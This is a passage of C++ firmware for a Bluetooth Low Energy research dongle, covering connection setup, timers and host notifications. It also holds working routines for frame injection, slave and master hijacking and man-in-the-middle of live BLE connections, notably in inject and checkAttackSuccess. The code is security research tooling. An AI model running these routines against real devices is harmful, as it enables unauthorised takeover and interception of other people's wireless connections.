	// If we successfully performed the MiTM, we have to mimick the slave behaviour too
	else if (this->attackStatus.successful && this->controllerState == PERFORMING_MITM) {
		this->enterSlaveMode();
	}
}

bool BLEController::masterRoleCallback(BLEPacket *pkt) {

	if (!this->masterPayload.transmitted) {

		if ((this->masterPayload.payload[0] & 0x10) != 0) {
			this->mdSequence = true;
			this->mdCount = 4;
		}
		else {
			this->mdCount = 0;
			this->mdSequence = false;
		}
		this->masterPayload.responseReceived = !BLEPacket::needResponse(this->masterPayload.payload, this->masterPayload.size);
		this->masterPayload.payload[0] = (this->masterPayload.payload[0] & 0xF3) | (this->simulatedMasterSequenceNumbers.nesn  << 2) | (this->simulatedMasterSequenceNumbers.sn << 3);
		this->radio->send(this->masterPayload.payload,this->masterPayload.size,BLEController::channelToFrequency(this->channel),this->channel);

	}
	else {
		this->temporaryPayload.payload[0] = (0x01 & 0xF3) | (this->simulatedMasterSequenceNumbers.nesn  << 2) | (this->simulatedMasterSequenceNumbers.sn << 3);
		this->temporaryPayload.payload[1] = 0x00;
		this->temporaryPayload.size = 2;
		this->radio->send(this->temporaryPayload.payload, this->temporaryPayload.size, BLEController::channelToFrequency(this->channel), this->channel);
	}
	this->encryptionData.direction = 1 - this->encryptionData.direction;
	return true;
}

bool BLEController::slaveRoleCallback(BLEPacket *pkt) {
    if (this->controllerState == PERFORMING_MITM) {
        this->updateSimulatedSlaveSequenceNumbers(
                this->masterSequenceNumbers.nesn,
                (this->masterSequenceNumbers.sn == this->simulatedSlaveSequenceNumbers.nesn)?((this->simulatedSlaveSequenceNumbers.nesn + 1) % 2):this->simulatedSlaveSequenceNumbers.nesn
        );

        if (!this->slavePayload.transmitted) {
            this->slavePayload.payload[0] = (this->slavePayload.payload[0] & 0xF3) | (this->simulatedSlaveSequenceNumbers.nesn  << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3);
            this->radio->updateTXBuffer(this->slavePayload.payload,this->slavePayload.size);
            this->slavePayload.transmitted = true;
            //Core::instance->pushMessageToQueue(new SendPayloadResponse(0x02,true));
        }
        else {
            uint8_t tx_buffer[2];
            tx_buffer[0] = (0x01 & 0xF3) | (this->simulatedSlaveSequenceNumbers.nesn  << 2) | (this->simulatedSlaveSequenceNumbers.sn << 3);
            tx_buffer[1] = 0x00;
            this->radio->updateTXBuffer(tx_buffer,2);
        }
    }
    return false;
}

void BLEController::checkAttackSuccess() {
	// We check if the injection was successful


	if (
			(this->attackStatus.attack == BLE_ATTACK_FRAME_INJECTION_TO_SLAVE  ||
			this->attackStatus.attack == BLE_ATTACK_MASTER_HIJACKING ||
			this->attackStatus.attack == BLE_ATTACK_MITM) &&
			this->attackStatus.injecting
		) {
			if (this->attackStatus.injectionTimestamp + BLE_IFS + ((BLE_1MBPS_PREAMBLE_SIZE+ACCESS_ADDRESS_SIZE+CRC_SIZE+this->attackStatus.size)*8) - 15 < this->lastSlaveTimestamp &&
			this->attackStatus.injectionTimestamp + BLE_IFS + ((BLE_1MBPS_PREAMBLE_SIZE+ACCESS_ADDRESS_SIZE+CRC_SIZE+this->attackStatus.size)*8) + 15 > this->lastSlaveTimestamp &&
			this->attackStatus.injectedSequenceNumbers.nesn == this->slaveSequenceNumbers.sn &&
			((this->attackStatus.injectedSequenceNumbers.sn + 1)%2) == this->slaveSequenceNumbers.nesn
			) {
				if (!this->attackStatus.successful) {
					Core::instance->getLedModule()->on(LED2);
					Core::instance->getLedModule()->setColor(GREEN);

					this->sendInjectionReport(true,this->attackStatus.injectionCounter);
					if (this->attackStatus.attack == BLE_ATTACK_FRAME_INJECTION_TO_SLAVE) {
						this->controllerState = SNIFFING_CONNECTION;
						this->attackStatus.attack = BLE_ATTACK_NONE;
					}
				}
				this->attackStatus.running = false;
				this->attackStatus.successful = true;
			}
			this->attackStatus.injecting = false;
	}
	if (
			(this->attackStatus.attack == BLE_ATTACK_FRAME_INJECTION_TO_MASTER) &&
			this->attackStatus.injecting
		) {
			if (this->attackStatus.injectionCounter > 1) {
				if (!this->attackStatus.successful) {
					this->exitSlaveMode();
					Core::instance->getLedModule()->on(LED2);
					Core::instance->getLedModule()->setColor(GREEN);

					this->sendInjectionReport(true,this->attackStatus.injectionCounter);
					this->attackStatus.injecting = false;
					this->controllerState = SNIFFING_CONNECTION;
					this->attackStatus.attack = BLE_ATTACK_NONE;
					this->attackStatus.injectionCounter = 0;
				}
				this->attackStatus.running = false;
				this->attackStatus.successful = true;

		}
	}
	// In the specific case of slave hijacking, we relies on an hijacking counter to check the attack success
	else if (this->attackStatus.attack == BLE_ATTACK_SLAVE_HIJACKING) {
		this->attackStatus.hijackingCounter = (this->packetCount <= 1 ? this->attackStatus.hijackingCounter + 1 : 0);
		if (this->attackStatus.hijackingCounter > (uint32_t)(this->latency)) {
			if (!this->attackStatus.successful)  {
				//We are sending a notification to Host
				this->sendConnectionReport(ATTACK_SUCCESS);
				Core::instance->getLedModule()->on(LED2);
				Core::instance->getLedModule()->setColor(GREEN);

				this->injectionTimer->stop();
				this->injectionTimer->release();
				this->injectionTimer = NULL;

				this->controllerState = SIMULATING_SLAVE;
				this->enterSlaveMode();
			}
			this->attackStatus.running = false;
			this->attackStatus.successful = true;
		}
		this->attackStatus.injecting = false;
	}
	else if (this->attackStatus.attack == BLE_ATTACK_MASTER_HIJACKING) {

		if (this->attackStatus.nextInstant + 10 == this->connectionEventCount) {
			if (this->controllerState == SIMULATING_MASTER) { // attack successful
				// Successful attack !
				//We are sending a notification to Host
				this->sendConnectionReport(ATTACK_SUCCESS);
				Core::instance->getLedModule()->on(LED2);
				Core::instance->getLedModule()->setColor(GREEN);
			}
			else {
				// Attack failed
				this->controllerState = SNIFFING_CONNECTION;
				this->attackStatus.attack = BLE_ATTACK_NONE;
				//We are sending a notification to Host
				this->sendConnectionReport(ATTACK_FAILURE);
				Core::instance->getLedModule()->on(LED2);
				Core::instance->getLedModule()->setColor(RED);
			}
		}
	}
	else if (this->attackStatus.attack == BLE_ATTACK_MITM) {

		if (this->attackStatus.nextInstant + 10 == this->connectionEventCount) {
			if (this->controllerState == PERFORMING_MITM) { // attack successful
				// Successful attack !
				//We are sending a notification to Host
				this->sendConnectionReport(ATTACK_SUCCESS);
				Core::instance->getLedModule()->on(LED2);
				Core::instance->getLedModule()->setColor(GREEN);
			}
			else {
				// Attack failed
				this->controllerState = SNIFFING_CONNECTION;
				this->attackStatus.attack = BLE_ATTACK_NONE;
				//We are sending a notification to Host
				this->sendConnectionReport(ATTACK_FAILURE);
				Core::instance->getLedModule()->on(LED2);
				Core::instance->getLedModule()->setColor(RED);
			}
		}
	}
}


void BLEController::enterSlaveMode() {
	this->radio->setFastRampUpTime(false);
	this->radio->setInterFrameSpacing(145);
	this->radio->enableAutoTXafterRX();
	this->radio->reload();
}

void BLEController::enterSlaveInjectionMode(int ifs) {
	this->radio->setFastRampUpTime(false);
	this->radio->setInterFrameSpacing(ifs);
	this->radio->enableAutoTXafterRX();
	this->radio->reload();
}

void BLEController::exitSlaveMode() {
	this->radio->setFastRampUpTime(true);
	this->radio->setInterFrameSpacing(0);
	this->radio->disableAutoTXafterRX();
	this->radio->reload();
}

bool BLEController::inject() {

	if (this->attackStatus.attack != BLE_ATTACK_NONE) {
		if (!this->attackStatus.injecting) {
			uint8_t *payload = (uint8_t *)malloc(sizeof(uint8_t) * this->attackStatus.size);
			for (size_t i=0;i<this->attackStatus.size;i++) payload[i] = this->attackStatus.payload[i];
			payload[0] = (payload[0] & 0xF3) | (((this->slaveSequenceNumbers.sn+1)%2) << 2)|(this->slaveSequenceNumbers.nesn << 3);
			this->attackStatus.injectionTimestamp = TimerModule::instance->getTimestamp();
			this->radio->send(payload,this->attackStatus.size,BLEController::channelToFrequency(this->channel),this->channel);
			Core::instance->getLedModule()->toggle(LED2);
			this->updateInjectedSequenceNumbers(this->slaveSequenceNumbers.nesn,(this->slaveSequenceNumbers.sn+1)%2);

			this->attackStatus.injectionCounter++;
			this->attackStatus.injecting = true;

			free(payload);
		}
	}
	return false;
}

BLEControllerState BLEController::getState() {
	return this->controllerState;
}

void BLEController::sendInjectionReport(bool status, uint32_t injectionCount) {
    /* Craft an injection report notification. */
    whad::NanoPbMsg *notification = new whad::ble::Injected(this->accessAddress, injectionCount, status);

    /* Add notification to our message queue. */
	Core::instance->pushMessageToQueue(notification);

    /* Free notification wrapper. */
    delete notification;
}

void BLEController::sendAdvIntervalReport(uint32_t interval) {
	//Core::instance->pushMessageToQueue(new AdvIntervalReportNotification(interval));
}
void BLEController::sendAccessAddressReport(uint32_t accessAddress, uint32_t timestamp, int32_t rssi) {
    /* Craft an access address report. */
    whad::NanoPbMsg *notification = new whad::ble::AccessAddressDiscovered(accessAddress, timestamp, rssi);

    /* Add notification to our message queue. */
	Core::instance->pushMessageToQueue(notification);

    /* Free notification wrapper. */
    delete notification;
}

void BLEController::sendExistingConnectionReport(uint32_t accessAddress, uint32_t crcInit, uint8_t *channelMap, uint16_t hopInterval, uint8_t hopIncrement) {
    whad::ble::ChannelMap *chanMap;

    /* Craft an existing connection report notification. */
    if (channelMap != NULL) {
        chanMap = new whad::ble::ChannelMap(channelMap);
    } else {
        chanMap = new whad::ble::ChannelMap();
    }
    whad::NanoPbMsg *notification = new whad::ble::Synchronized(accessAddress, crcInit, hopInterval, hopIncrement, *chanMap, this->getPhy());

    /* Add notification to our message queue. */
	Core::instance->pushMessageToQueue(notification);

    /* Free notification wrapper. */
    delete notification;
}

void BLEController::sendConnectionReport(ConnectionStatus status) {
    whad::NanoPbMsg *notification = NULL;

    switch (status)
    {
        case CONNECTION_STARTED:
        {
            /* Craft a synchronization notification. */
            notification = new whad::ble::Synchronized(
                this->accessAddress, this->crcInit, this->hopInterval, this->hopIncrement,
                whad::ble::ChannelMap(this->channelMap), this->getPhy()
            );
        }
        break;

        case DISCONNECTED:
        {
            /* Craft a disconnected notification. */
            notification = new whad::ble::Disconnected(0, 0x16);
        }
        break;

        case CONNECTION_LOST:
        {
            /* Craft a connection lost notification. */
            notification = new whad::ble::Desynchronized(this->accessAddress);
        }
        break;

        case ATTACK_SUCCESS:
        {
            if (this->attackStatus.attack == BLE_ATTACK_MITM ||
                this->attackStatus.attack == BLE_ATTACK_MASTER_HIJACKING  ||
                this->attackStatus.attack == BLE_ATTACK_SLAVE_HIJACKING)
            {
                notification = new whad::ble::Hijacked(this->accessAddress, true);
            }
        }
        break;

        case ATTACK_FAILURE:
        {
            if (this->attackStatus.attack == BLE_ATTACK_MITM ||
                this->attackStatus.attack == BLE_ATTACK_MASTER_HIJACKING  ||
                this->attackStatus.attack == BLE_ATTACK_SLAVE_HIJACKING)
            {
                notification = new whad::ble::Hijacked(this->accessAddress, false);
            }
        }
        break;

        default:
        {
            notification = NULL;
        }
        break;
    }

    /* If a notification has to be sent, process it. */
    if (notification != NULL)
    {
        /* Add notification to our message queue. */
        Core::instance->pushMessageToQueue(notification);

        /* Free notification wrapper. */
        delete notification;
    }
}


void BLEController::releaseTimers() {
	if (this->connectionTimer != NULL) {
		this->connectionTimer->stop();
		this->connectionTimer->release();
		this->connectionTimer = NULL;
	}
	if (this->injectionTimer != NULL) {
		this->injectionTimer->stop();
		this->injectionTimer->release();
		this->injectionTimer = NULL;
	}
	if (this->masterTimer != NULL) {
		this->masterTimer->stop();
		this->masterTimer->release();
		this->masterTimer = NULL;
	}
	if (this->discoveryTimer != NULL) {
		this->discoveryTimer->stop();
		this->discoveryTimer->release();
		this->discoveryTimer = NULL;
	}
	if (this->initTimer != NULL) {
		this->initTimer->stop();
		this->initTimer->release();
		this->initTimer = NULL;
	}
	if (this->timeoutTimer != NULL) {
		this->timeoutTimer->stop();
		this->timeoutTimer->release();
		this->timeoutTimer = NULL;
	}
	if (this->scanningTimer != NULL) {
		this->scanningTimer->stop();
		this->scanningTimer->release();
		this->scanningTimer = NULL;
	}
	if (this->advertisingTimer != NULL) {
		this->advertisingTimer->stop();
		this->advertisingTimer->release();
		this->advertisingTimer = NULL;
	}
}

void BLEController::sendTriggeredReport(uint8_t id) {
    /* Craft a triggered notification. */
    whad::NanoPbMsg *notification = new whad::ble::Triggered(id);

    /* Add notification to our message queue. */
	Core::instance->pushMessageToQueue(notification);

    /* Free notification wrapper. */
    delete notification;
}

void BLEController::sendConnectedReport() {
	uint8_t initiator[6] = {
		this->own.bytes[0],
		this->own.bytes[1],
		this->own.bytes[2],
		this->own.bytes[3],
		this->own.bytes[4],
		this->own.bytes[5]
	};
	uint8_t responder[6] = {
		this->connectionInitiationData.responder.bytes[5],
		this->connectionInitiationData.responder.bytes[4],
		this->connectionInitiationData.responder.bytes[3],
		this->connectionInitiationData.responder.bytes[2],
		this->connectionInitiationData.responder.bytes[1],
		this->connectionInitiationData.responder.bytes[0]

	};


    whad::ble::BDAddress initiatorAddr(
        this->ownRandom?whad::ble::AddressRandom:whad::ble::AddressPublic,
        initiator
    );
    whad::ble::BDAddress responderAddr(
        this->connectionInitiationData.responderRandom?whad::ble::AddressRandom:whad::ble::AddressPublic,
        responder
    );

    /* Craft a connected notification, enqueue and free wrapper. */
    whad::NanoPbMsg *notification = new whad::ble::Connected(0, responderAddr, initiatorAddr, this->getPhy());
	Core::instance->pushMessageToQueue(notification);
    delete notification;
}

void BLEController::sendSlaveConnectedReport() {
	uint8_t responder[6] = {
		this->own.bytes[5],
		this->own.bytes[4],
		this->own.bytes[3],
		this->own.bytes[2],
		this->own.bytes[1],
		this->own.bytes[0]
	};

    whad::ble::BDAddress responderAddr(
        this->connectionInitiationData.responderRandom?whad::ble::AddressRandom:whad::ble::AddressPublic,
        responder
    );

	uint8_t initiator[6] = {
		this->connectionInitiationData.responder.bytes[5],
		this->connectionInitiationData.responder.bytes[4],
		this->connectionInitiationData.responder.bytes[3],
		this->connectionInitiationData.responder.bytes[2],
		this->connectionInitiationData.responder.bytes[1],
		this->connectionInitiationData.responder.bytes[0]

	};

    whad::ble::BDAddress initiatorAddr(
        this->ownRandom?whad::ble::AddressRandom:whad::ble::AddressPublic,
        initiator
    );

    /* Craft a connected notification. */
    whad::NanoPbMsg *notification = new whad::ble::Connected(
        0,              /* Connection handle */
        responderAddr,  /* Responder BD address */
        initiatorAddr,  /* Initiator BD address */
        this->getPhy()  /* Current PHY settings */
    );

    /* Add notification to our message queue. */
    Core::instance->pushMessageToQueue(notification);

    /* Free notification wrapper. */
    delete notification;
}

void BLEController::connect(uint8_t *address, bool random) {
	uint8_t channelMap[5] = {
		0xFF,
		0xFF,
		0xFF,
		0xFF,
		0x1F
	};
	this->connect(address, random, 0x23a3d487, 0x049095, 3,9,56,0,42,1,9,channelMap);
}

bool BLEController::goToNextInitiationChannel() {
	if (this->sync) {
		return false;
	}
	else {
		if (this->channel == 37) {
			this->setChannel(38);
		}
		else if (this->channel == 38){
			this->setChannel(39);
		}
		else {
			this->setChannel(37);
		}
		this->connect(
			this->connectionInitiationData.responder.bytes,
			this->connectionInitiationData.responderRandom,
			this->connectionInitiationData.accessAddress,
			this->connectionInitiationData.crcInit,
			this->connectionInitiationData.windowSize,
			this->connectionInitiationData.windowOffset,
			this->connectionInitiationData.hopInterval,
			this->connectionInitiationData.slaveLatency,
			this->connectionInitiationData.timeout,
			this->connectionInitiationData.sca,
			this->connectionInitiationData.hopIncrement,
			this->connectionInitiationData.channelMap
		);
		return true;
	}
}


static inline uint64_t ccm_get_packet_counter(EncryptionData *d)
{
    uint64_t c = 0;
    for (int i = 0; i < 5; i++) {
        c |= ((uint64_t)d->pktctr[i]) << (8 * i);
    }
    return c;
}

void ccm_set_packet_counter(EncryptionData *d, uint64_t counter)
{
    // CCM n’utilise que 39 bits
    counter &= 0x7FFFFFFFFFULL;

    d->pktctr[0] = (uint8_t)( counter        & 0xFF);        // LSB
    d->pktctr[1] = (uint8_t)((counter >> 8 ) & 0xFF);
    d->pktctr[2] = (uint8_t)((counter >> 16) & 0xFF);
    d->pktctr[3] = (uint8_t)((counter >> 24) & 0xFF);
    d->pktctr[4] = (uint8_t)((counter >> 32) & 0x7F);        // bits 0..6
    d->pktctr[5] = 0;                                        // ignored
    d->pktctr[6] = 0;                                        // ignored
    d->pktctr[7] = 0;                                        // ignored
}

void BLEController::connect(uint8_t *address, bool random,  uint32_t accessAddress,  uint32_t crcInit, uint8_t windowSize, uint16_t windowOffset, uint16_t hopInterval, uint16_t slaveLatency, uint16_t timeout, uint8_t sca, uint8_t hopIncrement, uint8_t *channelMap) {
	// Configure connection parameters according to provided arguments
	memcpy(this->connectionInitiationData.responder.bytes, address, 6);
	this->connectionInitiationData.responderRandom = random;
	this->connectionInitiationData.accessAddress = accessAddress;
	this->connectionInitiationData.crcInit = crcInit;
	this->connectionInitiationData.windowSize = windowSize;
	this->connectionInitiationData.windowOffset = windowOffset;
	this->connectionInitiationData.hopInterval = hopInterval;
	this->connectionInitiationData.slaveLatency = slaveLatency;
	this->connectionInitiationData.timeout = timeout;
	this->connectionInitiationData.sca = sca;
	this->connectionInitiationData.hopIncrement = hopIncrement;
	memcpy(this->connectionInitiationData.channelMap, channelMap, 5);
	this->releaseTimers();
	if (this->scanningTimer == NULL) {
		this->scanningTimer = this->timerModule->getTimer();
	}
	
    this->scanningTimer->setMode(REPEATED);
	this->scanningTimer->setCallback((ControllerCallback)&BLEController::goToNextInitiationChannel, this);
	this->scanningTimer->update(500000);
	this->scanningTimer->start();

	// Configure encryption counter
	ccm_set_packet_counter(&(this->encryptionData),  0);

	// Configure Hardware to monitor advertisements
	this->setHardwareConfiguration(0x8e89bed6,0x555555);

	this->radio->setFastRampUpTime(false);
	this->radio->setInterFrameSpacing(150);
	this->radio->enableAutoTXafterRX();

	// Build connection request
	size_t connection_request_size;
	uint8_t *connection_request;

	BLEPacket::forgeConnectionRequest(
			&connection_request,
			&connection_request_size,
			this->own.bytes,
			this->ownRandom,
			this->connectionInitiationData.responder.bytes,
			this->connectionInitiationData.responderRandom,
			this->connectionInitiationData.accessAddress,
			this->connectionInitiationData.crcInit,
			this->connectionInitiationData.windowSize ,
			this->connectionInitiationData.windowOffset,
			this->connectionInitiationData.hopInterval,
			this->connectionInitiationData.slaveLatency,
			this->connectionInitiationData.timeout,
			this->connectionInitiationData.sca,
			this->connectionInitiationData.hopIncrement,
			this->connectionInitiationData.channelMap
	);

    /* Disable radio first. */
    this->radio->disable();

	/* Configure radio to monitor only advertisements from targeted device (hardware filter needed) */
	this->setFilter(true, address[0], address[1], address[2], address[3], address[4], address[5], FilterMode::RxTx);

	/* Copy the connection request into radio's TX buffer. */
	this->radio->updateTXBuffer(connection_request, connection_request_size);
	free(connection_request);

	/* Entering connection initiation mode. */
	this->controllerState = CONNECTION_INITIATION;

    /* 
     * Enable radio. Radio will be configured in RX mode by default with auto TX and address filtering.
     * Only a PDU coming from the target BLE device will cause the radio to send our connection request,
     * and the controller will be notified of this received PDU as soon as it is received (while the radio
     * is sending the connection request in response).
     *
     * Enabling the radio basically starts the automatic connection request transmission and the received
     * advertising PDU (from our target device) is handled by the controller's onReceive() method, causing
     * it to send the first connection packet and synchronize with the target device.
     */
    this->radio->enable();
}



void BLEController::initializeConnection() {
	// We update the parameters needed to follow the connection
	this->updateHopInterval(this->connectionInitiationData.hopInterval);
	this->updateHopIncrement(this->connectionInitiationData.hopIncrement);
	this->updateChannelsInUse(this->connectionInitiationData.channelMap);

	this->emptyTransmitIndicator = true;

	this->radio->disableFilter();
	this->radio->disableAutoTXafterRX();
	this->radio->setFastRampUpTime(true);

	this->latency = this->connectionInitiationData.slaveLatency;

	this->packetCount = 0;
	this->connectionEventCount = 0;

	// Reset attack status
	this->attackStatus.attack = BLE_ATTACK_NONE;
	this->attackStatus.running = false;
	this->attackStatus.injecting = false;
	this->attackStatus.successful = false;

	// Initially, we are not synchronized
	this->sync = false;

	// This counter indicates if we have lost the connection
	this->desyncCounter = 0;


	// We calculate the first channel
	this->lastUnmappedChannel = 0;
	this->channel = this->nextChannel();

	this->masterPayload.transmitted = true;
	this->mdSequence = false;
	this->mdCount = 0;

	this->clearConnectionUpdate();
    this->clearPhyUpdate();

	// Radio configuration
	this->setHardwareConfiguration(this->connectionInitiationData.accessAddress, this->connectionInitiationData.crcInit);

	// Timers configuration
	if (this->connectionTimer == NULL) {
		this->connectionTimer = this->timerModule->getTimer();
		this->connectionTimer->setMode(REPEATED);
		this->connectionTimer->setCallback((ControllerCallback)&BLEController::goToNextChannel, this);
		this->connectionTimer->update(this->hopInterval * 1250UL - 250);
		this->connectionTimer->start();
	}

	if (this->masterTimer == NULL) {
		this->masterTimer = TimerModule::instance->getTimer();
		this->masterTimer->setMode(REPEATED);
		this->masterTimer->setCallback((ControllerCallback)&BLEController::masterRoleCallback, this);
		this->masterTimer->update(this->hopInterval * 1250UL);
		this->masterTimer->start();
	}

	this->setAnchorPoint(TimerModule::instance->getTimestamp());

	this->masterSCA = this->connectionInitiationData.sca;
	this->slaveSCA = 20;

	if (this->timeoutTimer == NULL) {
		this->timeoutTimer = this->timerModule->getTimer();
		this->timeoutTimer->setMode(REPEATED);
		this->timeoutTimer->setCallback((ControllerCallback)&BLEController::checkSynchronization, this);
		this->timeoutTimer->update(this->hopInterval * 1250UL);
		this->timeoutTimer->start();
	}
}

bool BLEController::sendFirstConnectionPacket() {
    this->initializeConnection();
	this->simulatedMasterSequenceNumbers.nesn = 0;
	this->simulatedMasterSequenceNumbers.sn = 0;

	this->temporaryPayload.payload[0] = (0x01 & 0xF3) | (this->simulatedMasterSequenceNumbers.nesn  << 2) | (this->simulatedMasterSequenceNumbers.sn << 3);
	this->temporaryPayload.payload[1] = 0x00;
	this->temporaryPayload.size = 2;
	this->radio->send(this->temporaryPayload.payload, this->temporaryPayload.size, BLEController::channelToFrequency(this->channel), this->channel);
    return false;
}

/**
 * Called by initTimer shortly before the first transmit window opens, once a
 * CONNECT_REQ has been received while advertising.
 *
 * Switches the radio to slave mode (no fast ramp-up, T_IFS = 145us, auto-TX
 * after RX). This must run from timer context: calling enterSlaveMode() (and
 * thus Radio::reload()) from within RADIO_IRQHandler makes the handler re-point
 * PACKETPTR to the TX buffer on top of the freshly restarted RX.
 */
bool BLEController::prepareSlaveConnection() {
    char msg[256];
    snprintf(msg, 256, "prepareSlaveConnection");
    Core::instance->sendVerbose((const char *)msg);
	if (this->controllerState == CONNECTION_INITIATION_SLAVE) {
		this->enterSlaveMode();
        snprintf(msg, 256, "Slave mode entered");
        Core::instance->sendVerbose((const char *)msg);
	}
	return false;
}

void BLEController::connectionInitiationAdvertisementProcessing(BLEPacket *pkt) {
	// Update the packet direction
	pkt->updateSource(DIRECTION_UNKNOWN);
	// Transmit the packet to host
	this->addPacket(pkt);

	if (pkt->extractAdvertisementType() == ADV_IND) {
		if (this->initTimer == NULL) {
			this->initTimer = this->timerModule->getTimer();
			this->initTimer->setMode(SINGLE_SHOT);
			this->initTimer->setCallback((ControllerCallback)&BLEController::sendFirstConnectionPacket, this);
			/* Anchor to this ADV_IND's own hardware-captured reception
			 * timestamp, not "now": addPacket() above already ran the full
			 * synchronous reporting pipeline (BLEPacket/WHAD message
			 * allocation and serialization, queue push), and under RF
			 * traffic load that delay alone is enough to push a plain
			 * start() past this timer's intended BLE slot. */
			this->initTimer->update(150 + 43*8 + 1250 + this->connectionInitiationData.windowOffset * 1250);
			this->initTimer->start(pkt->getTimestamp());
		}
	}

}

void BLEController::connectionInitiationConnectedProcessing(BLEPacket *pkt) {
	if (!this->sync) {
		this->sync = true;

        bsp_board_led_on(0);

        /* No empty PDUs. */
        this->setEmptyTransmitIndicator(false);

		this->controllerState = SIMULATING_MASTER;
		this->sendConnectedReport();
	}
}

void BLEController::connectionInitiationConnectedSlaveProcessing(BLEPacket *pkt) {

	if (!this->sync) {
		this->sync = true;

		this->setAnchorPoint(pkt->getTimestamp());
		pkt->setConnectionHandle(0);

		bsp_board_led_on(0);
		bsp_board_led_on(1);
		this->slavePayload.transmitted = true;
        this->slavePayload.loaded = false;
		this->slavePayload.responseReceived = false;

		this->setEmptyTransmitIndicator(false);

		this->controllerState = SIMULATING_SLAVE;
		this->sendSlaveConnectedReport();

        /* Update packet direction and process it. */
        pkt->updateSource(DIRECTION_MASTER_TO_SLAVE);
        this->masterPacketProcessing(pkt);
	}
}
void BLEController::advertisementScanningProcessing(BLEPacket *pkt) {
    /* If in active scan mode and no scan request sent, let's send a new scan request. */
    if (this->activeScanning && !this->scanReqSent) {
		// Build connection request
		size_t scan_request_size;
		uint8_t *scan_request;

		uint8_t address[6];
		bool random;
		if (pkt->extractAdvertiserAddress(address, &random)) {
            /* Scan request planned for TX. */
            this->scanReqSent = true;

			BLEPacket::forgeScanRequest(
					&scan_request,
					&scan_request_size,
					this->own.bytes,
					this->ownRandom,
					address,
					random
			);

            /* Configure a timeout timer to discard the scan request if no response is received after a delay. */
            if (this->timeoutTimer == NULL) {
                this->timeoutTimer = this->timerModule->getTimer();
            }

            this->timeoutTimer->setMode(SINGLE_SHOT);
            this->timeoutTimer->setCallback((ControllerCallback)&BLEController::scanReqFailed, this);
            this->timeoutTimer->update(this->scanningInterval);
            this->timeoutTimer->start();

            /*
             * Reconfigure radio to enable TX filtering with auto TX. In this mode,
             * radio will continue sending all received PDUs but will send our TX buffer
             * only if the AdvA field matches the given address.
             *
             * Once the scan request sent, TX buffer will be empty and we can send another
             * scan request for another device.
             */
            
            this->radio->disable();
            this->setFilter(true, address[0], address[1], address[2], address[3], address[4], address[5], FilterMode::TxOnly);
            this->radio->setFastRampUpTime(false);
            this->radio->setInterFrameSpacing(150);
            this->radio->enableAutoTXafterRX();
			this->radio->setInterFrameSpacing(145);
			this->radio->setFastRampUpTime(false);
			this->radio->updateTXBuffer(scan_request, scan_request_size);
			free(scan_request);
            this->radio->enable();
        }
	}
	// Update the packet direction
	pkt->updateSource(DIRECTION_UNKNOWN);
	// Transmit the packet to host
	this->addPacket(pkt);
}
void BLEController::advertisementSniffingProcessing(BLEPacket *pkt) {
	// Release all timers
	this->releaseTimers();

		// Check the indicators and the packet type to decide if the packet must be transmitted to host
	if (!this->follow || this->advertisementsTransmitIndicator || pkt->extractAdvertisementType() == CONNECT_REQ) {
		// Update the packet direction
		pkt->updateSource(DIRECTION_UNKNOWN);
		// Transmit the packet to host
		this->addPacket(pkt);
	}

	// We receive a CONNECT_REQ and the follow mode is enabled...
	if (pkt->extractAdvertisementType() == CONNECT_REQ && this->follow) {
		// Start following the connection
		this->followConnection(
            (pkt->extractChSel()==1)?CSA2:CSA1,
			pkt->extractHopInterval(),
			pkt->extractHopIncrement(),
			pkt->extractChannelMap(),
			pkt->extractAccessAddress(),
			pkt->extractCrcInit(),
			pkt->extractSCA(),
			pkt->extractLatency(),
            pkt->extractWindowOffset(),
            pkt->extractWindowSize()
		);
	}

}

void BLEController::advertisingIntervalEstimationProcessing(BLEPacket *pkt) {
	// If we are on the first channel (37)
	if (this->getChannel() == 37) {
		// Store the current timestamp
		this->timestampsFirstChannel[this->collectedIntervals] = pkt->getTimestamp();
		// Jumps to the last channel (39)
		this->setChannel(39);
	}
	// If we are on the last channel (39)
	else if (this->getChannel() == 39){
		// Store the current timestamp
		this->timestampsThirdChannel[this->collectedIntervals] = pkt->getTimestamp();
		// Increment the counter to indicate the next free slot
		this->collectedIntervals++;
		// If we reach the advertising report size
		if (this->collectedIntervals == ADV_REPORT_SIZE) {
			// Calculate the advertising interval estimation and transmit an advertising report to host
			this->calculateAdvertisingIntervals();
		}
		// Jumps to first channel (37)
		this->setChannel(37);
	}
}

void BLEController::connectionManagementProcessing(BLEPacket *pkt) {
	// We receive a connection update request ....
	if (pkt->isLinkLayerConnectionUpdateRequest()) {
		// prepare a new update
		this->prepareConnectionUpdate(pkt->extractInstant(),pkt->extractHopInterval(),pkt->extractWindowSize(), pkt->extractWindowOffset(),pkt->extractLatency());
	}

	// We receive a channel map request ...
	else if (pkt->isLinkLayerChannelMapRequest()) {
		// prepare a new update
		this->prepareConnectionUpdate(pkt->extractInstant(),pkt->extractChannelMap());

		// If we are currently performing a Man-in-the-Middle attack, propagates the event to the slave
		if (this->controllerState == PERFORMING_MITM) {
			uint8_t *channel_map_request;
			size_t channel_map_request_size;
			BLEPacket::forgeChannelMapRequest(&channel_map_request, &channel_map_request_size,pkt->extractInstant(),pkt->extractChannelMap());
			this->setMasterPayload(channel_map_request,channel_map_request_size);
		}

	}
    // We receive a PHY update
    else if (pkt->isLinkLayerPhyUpdateInd()) {
        // prepare a PHY update, will be applied at given instant.
        this->preparePhyUpdate(pkt->extractInstant(), pkt->extractPhyC2P(), pkt->extractPhyP2C());
    }

	// We receive a terminate ind ...
	else if (pkt->isLinkLayerTerminateInd()) {
		// Close the connection
		this->connectionLost();
	}
}


void BLEController::disconnect() {
	/** 
     * Must release timers when disconnecting from either an established
	 * connection (SIMULATING_MASTER) or a still-in-progress connection
	 * attempt (CONNECTION_INITIATION: connectionTimer/timeoutTimer/
	 * initTimer started by connect()/initializeConnection()). Without this,
	 * a Disconnect sent before the connection fully establishes leaves
	 * those timers allocated and never released, and enough such cycles
	 * exhaust the timer pool (TimerModule only has 10 slots) - which then
	 * crashes the next time any getTimer() call elsewhere in this
	 * controller dereferences its unchecked NULL result.
     **/
	if (this->controllerState == SIMULATING_MASTER) {
		uint8_t *terminate_ind;
		size_t terminate_ind_size;
		BLEPacket::forgeTerminateInd(&terminate_ind, &terminate_ind_size,0x13);
		this->setMasterPayload(terminate_ind,terminate_ind_size);
		this->connectionLost();
	}
	else if (this->controllerState == CONNECTION_INITIATION) {
		this->releaseTimers();
	}
}
void BLEController::masterPacketProcessing(BLEPacket *pkt) {
	// Update master's last timestamp and control flow counters
	this->lastMasterTimestamp = pkt->getTimestamp();
	this->updateMasterSequenceNumbers(pkt->extractSN(),pkt->extractNESN());

